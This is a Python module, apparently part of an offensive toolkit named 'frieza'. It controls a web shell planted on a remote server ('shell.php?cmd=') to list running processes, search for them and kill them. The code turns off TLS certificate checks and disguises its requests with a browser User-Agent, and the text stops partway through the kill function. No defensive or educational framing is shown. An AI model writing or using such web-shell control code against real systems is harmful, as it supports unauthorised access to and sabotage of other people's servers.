# ============================================================================
# FILE: frieza/modules/process_listing.py - FULLY FLESHED OUT
# ============================================================================
import requests
import urllib3
from urllib.parse import quote

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class ProcessListing:
    """Process listing and management module."""
    
    def __init__(self, url, print_func=None):
        self.url = url
        self.print_func = print_func or (lambda x, c='white': print(x))
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.shell_url = f"{url}/shell.php"
    
    def list_processes(self):
        """
        List running processes on the remote system.
        
        Returns:
            str: Process listing
        """
        try:
            command = "ps aux"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            return response.text
        except Exception as e:
            return f"Error: {str(e)}"
    
    def find_process(self, process_name):
        """Search for specific process."""
        try:
            command = f"ps aux | grep {process_name}"
            response = self.session.get(f"{self.shell_url}?cmd={quote(command)}", timeout=10, verify=False)
            return response.text
        except Exception as e:
            return f"Error: {str(e)}"
    
    def kill_process(self, pid):
        """Kill a specific process."""
        try:
            command = f"kill -9 {pid}"
            response = self.session.get(f"{self.shell_url}